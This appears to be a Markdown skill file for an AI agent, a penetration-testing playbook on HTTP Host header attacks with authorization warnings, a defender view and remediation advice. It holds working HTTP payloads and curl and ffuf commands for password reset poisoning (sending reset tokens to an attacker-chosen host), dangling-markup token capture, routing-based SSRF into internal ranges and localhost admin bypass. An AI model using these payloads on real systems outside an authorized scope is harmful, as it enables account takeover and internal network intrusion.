---
name: godmode-host-header
description: "HTTP Host header attacks for authorized web and bug bounty testing: password reset poisoning (CVE-2025-61132), dangling markup in emails, routing-based SSRF through load balancers and proxies, Host-based access control bypass to internal admin panels, virtual host enumeration (ffuf, Burp Intruder), override headers (X-Forwarded-Host, X-Host, X-Forwarded-Server, X-HTTP-Host-Override, Forwarded), flawed validation (port, suffix, subdomain), duplicate Host, absolute-URL request lines, indented headers, connection-state attacks, cache-assisted persistence and Next.js Server Actions SSRF (CVE-2024-34351). Tools Param Miner, Collaborator Everywhere, ffuf. Load when an app reflects or routes on Host or builds absolute URLs behind a proxy or CDN. Do not use for request smuggling (use godmode-request-smuggling) or cache poisoning via other unkeyed inputs (use godmode-web-cache-poisoning)."
version: "1.0.0"
last_verified: "2026-12-31"
category: web
surface: "Web application / reverse proxy, load balancer and virtual hosting"
severity: high
difficulty: intermediate
triggers:
  - "host header injection"
  - "host header attack"
  - "password reset poisoning"
  - "x-forwarded-host"
  - "routing based ssrf"
  - "virtual host enumeration"
  - "vhost fuzzing"
  - "duplicate host header"
  - "absolute url request line"
  - "host header cache poisoning"
tags:
  - host-header
  - ssrf
  - password-reset
  - web
  - bug-bounty
mitre:
  - T1190
cwe:
  - CWE-20
  - CWE-640
  - CWE-918
owasp:
  - "A05:2021"
  - "A02:2025"
  - "WSTG-INPV-17"
capec:
  - CAPEC-664
tools:
  - burp-suite
  - param-miner
  - collaborator-everywhere
  - ffuf
  - interactsh
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-account-takeover
  - godmode-web-cache-poisoning
  - godmode-ssrf
  - godmode-request-smuggling
  - godmode-access-control
  - godmode-auth-bypass
  - godmode-asset-discovery
  - godmode-nextjs-rsc
  - godmode-edge-misconfiguration
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — HTTP Host header attacks"
    url: "https://portswigger.net/web-security/host-header"
    kind: docs
  - title: "PortSwigger Web Security Academy — How to identify and exploit HTTP Host header vulnerabilities"
    url: "https://portswigger.net/web-security/host-header/exploiting"
    kind: docs
  - title: "PortSwigger Web Security Academy — Password reset poisoning"
    url: "https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning"
    kind: docs
  - title: "James Kettle — Cracking the lens: targeting HTTP's hidden attack surface"
    url: "https://portswigger.net/research/cracking-the-lens-targeting-https-hidden-attack-surface"
    date: "2017-07-27"
    kind: research
  - title: "PortSwigger Research — Pwned as intended: weaponizing documentation at scale (Zakhar Fedotkin)"
    url: "https://portswigger.net/research/pwned-as-intended"
    date: "2026-12-12"
    kind: research
  - title: "CVE-2025-61132 — braindump Host header password reset poisoning (CVE record)"
    url: "https://www.cve.org/CVERecord?id=CVE-2025-61132"
    date: "2025-10-23"
    kind: cve
  - title: "GHSA-fr5h-rqp8-mj6g — Next.js Server Actions SSRF via Host header (CVE-2024-34351)"
    url: "https://github.com/vercel/next.js/security/advisories/GHSA-fr5h-rqp8-mj6g"
    date: "2024-05-09"
    kind: advisory
  - title: "Param Miner (PortSwigger) — README"
    url: "https://github.com/PortSwigger/param-miner"
    kind: tool
  - title: "Collaborator Everywhere (PortSwigger) — README"
    url: "https://github.com/PortSwigger/collaborator-everywhere"
    kind: tool
  - title: "ffuf — README"
    url: "https://github.com/ffuf/ffuf"
    kind: tool
  - title: "OWASP WSTG v4.2 — Testing for Host Header Injection"
    url: "https://wstg.owasp.org/v4.2/4-Web_Application_Security_Testing/"
    kind: standard
---

# HTTP Host Header Attacks

The Host header tells a server which site the client wants. Applications and infrastructure reuse it for far more: building absolute links in emails, choosing a backend, keying caches, gating admin panels to `localhost`, and deciding which tenant to load. Every one of those uses trusts a value the client sets. The attack surface splits in two: the **application** that reflects Host (reset poisoning, cache poisoning, link injection) and the **infrastructure** that routes on Host (routing-based SSRF, internal vhost access). Both are found with the same small set of header manipulations.

> **Authorization:** Only run these techniques against systems within a written, authorized scope (signed engagement, bug-bounty program policy, your own lab, or a CTF). Confirm scope and rules of engagement before acting. See `godmode-rules-of-engagement`. Reset poisoning is tested only against accounts you own. Routing-based SSRF reaches internal networks: confirm with an OAST callback and stop unless the program allows internal exploration. Never poison a shared cache with anything but a harmless marker on a cache-busted key.

## Quick Workflow

1. **Baseline:** send the request with the real Host; note status, length and any absolute URLs in the body or headers.
2. **Arbitrary Host:** set `Host: <oast>` (keep the TCP target the same). Error page, default vhost, or the same app?
3. **Reflection hunt:** if the app still answers, look for the injected value in links, `Location`, `<base>`, script `src`, canonical tags, emails.
4. **Validation bypass:** port, suffix, subdomain, duplicate Host, absolute-URL request line, indented header, override headers ([arsenal.md](arsenal.md) §1).
5. **Routing test:** OAST in Host with a different TCP target; any DNS/HTTP interaction from the target's infrastructure means it routes on Host.
6. **Escalate:** reset poisoning on your own account; vhost brute force on the same IP; `Host: localhost` and internal names for admin panels; cache persistence.
7. **Prove** with your own account or a cache-busted marker; report the exact header and where it is trusted.

---

## Reconnaissance & Surface Mapping

```bash
# where does the app build absolute URLs? (reset, invite, verification, OAuth redirect, sitemap, canonical)
curl -s https://target.example/ | grep -Eio '(href|src|action)="https?://[^"]+' | sort -u | head
# virtual hosts on the same front end: fuzz Host against the IP or main hostname, filter the default size
ffuf -u https://203.0.113.10/ -H 'Host: FUZZ.target.example' -w subdomains.txt -ac -mc all -fc 400,421
ffuf -u https://target.example/ -H 'Host: FUZZ' -w internal-names.txt -ac -mc all       # localhost, intranet, admin, ...
# hidden override headers the app honours
#   Burp: right-click request -> Extensions -> Param Miner -> Guess headers
#   Collaborator Everywhere: browse in-scope; issues list pingbacks from injected headers
```

Hosts behind a CDN: find the origin (`godmode-asset-discovery`) and repeat against it; origin servers often lack the CDN's Host checks.

---

## Detection & Triage

```http
GET / HTTP/1.1
Host: target.example:gm-port                  <- port not validated?

GET / HTTP/1.1
Host: notarget.example                         <- suffix match? (register a domain ending in the allowed name)

GET / HTTP/1.1
Host: target.example
Host: <oast>                                   <- duplicate Host, front and back pick different ones?

GET https://target.example/ HTTP/1.1
Host: <oast>                                   <- absolute URI vs Host disagreement

GET / HTTP/1.1
    Host: <oast>
Host: target.example                           <- indented (wrapped) header ignored by one hop only

GET / HTTP/1.1
Host: target.example
X-Forwarded-Host: <oast>                       <- override headers (X-Host, X-Forwarded-Server, X-HTTP-Host-Override, Forwarded: host=)
```

Decision tree:

- Injected value appears in a reset email link: password reset poisoning (high).
- Injected value appears in a cacheable response: cache poisoning candidate (`godmode-web-cache-poisoning`).
- OAST receives DNS or HTTP from target infrastructure while TCP goes to the real IP: routing-based SSRF (high to critical).
- Different content for `Host: localhost`, `Host: 127.0.0.1` or an internal name: Host-based ACL bypass or internal vhost.
- `421 Misdirected Request` or a generic default page: the front end enforces Host; try override headers and absolute-URL forms, then other ports and origins.
- First request on a keep-alive connection validated, later ones not: connection-state attack.

---

## Exploitation

### Password reset poisoning

```http
POST /forgot-password HTTP/1.1
Host: <oast>
Content-Type: application/x-www-form-urlencoded

email=victim@your-own-mailbox.test
```

If the email to your own victim mailbox contains `https://<oast>/reset?token=...`, the token goes to whoever controls that host when the victim (or an email security scanner that pre-fetches links) opens it. When Host itself is validated, repeat with each override header and with `Host: target.example:<port-payload>`. CVE-2025-61132 (braindump v0.4.14) is the textbook case: Flask `url_for(..., _external=True)` built the link from Host because `SERVER_NAME` was unset.

**Dangling markup variant:** when only part of the link is controllable (for example the port), inject markup that captures the rest of the email: `Host: target.example:'<a href="//<oast>/?`. Email clients do not run JavaScript, but an unclosed attribute can carry the token to your host when the victim clicks. PortSwigger Academy lists this as a separate lab.

### Routing-based SSRF

```http
GET / HTTP/1.1
Host: <oast>
```

An interaction from the target's egress means the load balancer or proxy forwards to whatever Host names. Then (only within scope) probe internal ranges with Burp Intruder on the Host value, for example `192.168.0.§0§` and `10.0.0.§0§`, looking for different responses; an admin panel reachable this way is the classic PortSwigger lab. Kettle's "Cracking the lens" (2017) documented this class across real infrastructure and released Collaborator Everywhere.

Variants:

```http
GET @internal-host/ HTTP/1.1                   <- proxy prefixes path with backend URL; '@' turns it into credentials
Host: target.example

GET http://internal-host/ HTTP/1.1             <- absolute-URL request line routed by the proxy
Host: target.example
```

### Host-based access control and internal vhosts

```http
GET /admin HTTP/1.1
Host: localhost
```

Also try `127.0.0.1`, `[::1]`, `0`, `admin.target.example`, `internal.target.example`, `intranet`, the bare IP, and names learned from TLS certificates, JS bundles and error messages (`godmode-info-disclosure`). An internal vhost served by the public front end is often a full staging or admin app.

### Connection-state attacks

Some front ends validate Host only on the first request of a connection, then forward later requests on the same connection to the same backend. In Burp Repeater: create a tab group with a normal request followed by one with `Host: 192.168.0.1` (or another internal name), and use "Send group in sequence (single connection)". A different response on the second request shows the issue. This overlaps with request smuggling primitives (`godmode-request-smuggling`).

### Cache-assisted persistence

A reflected Host or `X-Forwarded-Host` is often unexploitable alone (the victim's browser sends the real Host). If a cache keys on the real Host but the app reflects `X-Forwarded-Host`, one poisoned response is served to every visitor:

```http
GET /?cb=gm123 HTTP/1.1
Host: target.example
X-Forwarded-Host: <oast>
```

Use a unique cache buster (`cb=`) for every test so only your own request key is poisoned. Full method in `godmode-web-cache-poisoning`.

### Framework-specific: Next.js Server Actions (CVE-2024-34351)

Self-hosted Next.js 13.4.0 to before 14.1.1, using Server Actions that redirect to a relative path starting with `/`, fetched the redirect target from the host named in the `Host` header, so a modified Host made the server send requests to an attacker-chosen host (SSRF). Test by sending a Server Action request (`Next-Action` header) with `Host: <oast>` against your own deployment first; see `godmode-nextjs-rsc`.

### Edge and proxy debug features

"Pwned as intended" (Fedotkin, 2026-12-12) showed proxies honouring internal-only headers from the internet, for example Envoy `X-Envoy-*` headers when requests were misclassified as internal. Run Param Miner's header guessing with the research wordlist (`d0ge/bart`) against Host-routed front ends; see `godmode-edge-misconfiguration`.

### Host in back-end logic

Host reaches SQL (multi-tenant lookups), logs and templates. Test `Host: target.example'` and SSTI probes in Host only where the response changes with Host; see `godmode-sqli`, `godmode-ssti`.

---

## Current Techniques & Recent CVEs

| Date | Technique / CVE | Applies to | Notes |
|---|---|---|---|
| 2026-12-12 | Internal-only proxy headers honoured from outside | Envoy and CDN fronts | Fedotkin; Param Miner header guessing with the bart wordlist |
| 2025-10-23 | CVE-2025-61132 reset poisoning | braindump v0.4.14 (Flask) | `url_for(_external=True)` without `SERVER_NAME` |
| 2024-05-09 | CVE-2024-34351 Server Actions SSRF | Next.js 13.4.0 to < 14.1.1, self-hosted | Host controls the server-side redirect fetch |
| 2017-07-27 | Routing-based SSRF at scale | load balancers, reverse proxies | Kettle, Cracking the lens; Collaborator Everywhere |

---

## WAF / Filter / Defense Bypass

Validation ladder in [bypasses.md](bypasses.md): port and userinfo tricks, suffix and subdomain matching, case and trailing-dot forms, duplicate and wrapped headers, absolute-URL precedence, override header variants (including `Forwarded` RFC 7239 syntax), HTTP/2 `:authority` vs `host` disagreement, and connection reuse.

---

## Proving Impact (Safe PoC)

- **Reset poisoning:** request a reset for your own second account with the poisoned header; show the received email containing your OAST host and the token; show the OAST log entry when you click it; reset your own account with the token.
- **Routing SSRF:** show the OAST DNS/HTTP interaction with the target's egress IP; if allowed, one internal response that differs from the external default. Do not scan internal ranges beyond what the program allows.
- **Internal vhost or ACL bypass:** a screenshot of the login or banner of the internal app; do not log in.
- **Cache:** the poisoned marker served on your cache-busted URL from a second client; clear it afterwards if the cache supports purge, or let it expire on the short key.

---

## Detection / Defender View

- Requests whose Host is not one of the site's configured names (IP literals, `localhost`, unknown domains), especially reaching application code rather than a default vhost.
- Presence of `X-Forwarded-Host`, `X-Host`, `X-Forwarded-Server`, `X-HTTP-Host-Override` or `Forwarded` on requests arriving from the internet at the edge.
- Duplicate Host headers, absolute-form request lines from browsers, obs-fold (indented) headers: RFC 9112 requires a 400 for requests with more than one Host and rejection (or replacement with spaces) of obs-fold.
- Outbound connections from proxies or app servers to hosts that match request Host values (routing SSRF).
- Reset emails whose links point at a domain other than the canonical one (scan outbound mail templates).

---

## Remediation

- **Never build absolute URLs from request headers.** Use a configured canonical origin:
  - Django: set `ALLOWED_HOSTS` explicitly; build email links from a settings value, not `request.get_host()`.
  - Flask: set `SERVER_NAME` (fixes the CVE-2025-61132 pattern) or a fixed base URL for emails.
  - Rails: `config.hosts` (HostAuthorization) and `default_url_options[:host]` for mailers.
  - Laravel: enable `TrustHosts` middleware and set `APP_URL` for generated links.
  - Spring: only enable `ForwardedHeaderFilter` / `server.forward-headers-strategy` behind a proxy that strips client-supplied forwarding headers.
- **Edge:** a catch-all default server that rejects unknown hosts:

```nginx
server { listen 443 ssl default_server; server_name _; ssl_reject_handshake on; }
server { listen 443 ssl; server_name www.target.example; ... }
```

- **Proxies:** route on a fixed allow-list of hostnames, never pass Host through to an upstream resolver; strip or overwrite `X-Forwarded-*` and `Forwarded` from clients at the outermost hop.
- **Access control:** do not trust Host (or `X-Forwarded-For`) for admin gating; put internal apps on separate listeners or networks with authentication.
- **Caches:** include every header the app reflects in the cache key, or stop reflecting it.
- Patch Next.js to 14.1.1 or later for CVE-2024-34351.

---

## Engagement Cheatsheet

```bash
# reflection and routing
curl -s https://t/ -H 'Host: <oast>' -o /dev/null -w '%{http_code} %{size_download}\n'
for h in X-Forwarded-Host X-Host X-Forwarded-Server X-HTTP-Host-Override; do
  curl -s "https://t/?cb=$RANDOM" -H "$h: <oast>" | grep -c '<oast>'; done
curl -s "https://t/?cb=$RANDOM" -H 'Forwarded: host=<oast>' | grep -c '<oast>'
# reset poisoning on your own account
curl -s -X POST https://t/forgot -H 'Host: <oast>' -d 'email=you+victim@your-mailbox.test'
curl -s -X POST https://t/forgot -H 'X-Forwarded-Host: <oast>' -d 'email=you+victim@your-mailbox.test'
# vhosts and internal names
ffuf -u https://<ip>/ -H 'Host: FUZZ.t' -w subdomains.txt -ac -mc all
curl -s https://t/admin -H 'Host: localhost' -o /dev/null -w '%{http_code}\n'
# duplicate / absolute / wrapped: use Burp Repeater (curl normalizes these)
```

---

## Pitfalls & OPSEC

- curl and most HTTP libraries refuse or normalize duplicate Host, obs-fold and mismatched absolute URLs; use Burp Repeater or raw sockets for those tests.
- With HTTP/2, `:authority` replaces Host; test both `:authority` and an added `host` header in Burp's Inspector, and downgrade to HTTP/1.1 if the front end allows it.
- A reflected Host in the response body alone is usually informative: the victim's browser cannot send a forged Host. Chain it (reset email, cache, routing) before reporting.
- Email security scanners click links in reset emails: an OAST hit may come from a scanner, which still proves token leakage but explain it.
- Routing SSRF into internal ranges can hit production admin systems: stop at the first proof.
- Some programs list "Host header injection without impact" as out of scope; lead with the impact.

---

## Key References

- MITRE ATT&CK: T1190 · CWE-20, CWE-640, CWE-918 · OWASP A05:2021, A02:2025, WSTG-INPV-17 · CAPEC-664
- PortSwigger Academy, HTTP Host header attacks: https://portswigger.net/web-security/host-header · exploiting: https://portswigger.net/web-security/host-header/exploiting · password reset poisoning: https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning
- Kettle, Cracking the lens (2017-07-27): https://portswigger.net/research/cracking-the-lens-targeting-https-hidden-attack-surface
- Fedotkin, Pwned as intended (2026-12-12): https://portswigger.net/research/pwned-as-intended
- CVE-2025-61132: https://www.cve.org/CVERecord?id=CVE-2025-61132
- CVE-2024-34351: https://github.com/vercel/next.js/security/advisories/GHSA-fr5h-rqp8-mj6g
- Tools: https://github.com/PortSwigger/param-miner · https://github.com/PortSwigger/collaborator-everywhere · https://github.com/ffuf/ffuf
- OWASP WSTG v4.2: https://wstg.owasp.org/v4.2/4-Web_Application_Security_Testing/
- Payloads: [arsenal.md](arsenal.md) · bypass ladder: [bypasses.md](bypasses.md)
